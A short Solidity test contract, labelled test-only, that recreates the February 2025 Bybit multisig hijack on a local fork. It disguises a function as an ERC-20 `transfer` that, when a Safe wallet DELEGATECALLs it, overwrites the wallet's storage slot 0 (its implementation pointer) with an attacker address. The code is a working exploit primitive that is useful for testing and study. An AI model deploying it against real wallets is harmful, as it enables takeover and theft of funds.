// SPDX-License-Identifier: MIT
pragma solidity 0.8.28;

/// TEST ONLY. Re-creates the Bybit (21 Feb 2025) pattern with our own contract on a local fork.
/// Looks like an ERC-20 `transfer`, but when a Safe DELEGATECALLs it, it overwrites the Safe's
/// storage slot 0 (the singleton pointer) with `to`, hijacking the Safe.
contract AttackerSlotWriter {
    function transfer(address to, uint256) external {
        assembly {
            sstore(0, to)
        }
    }
}
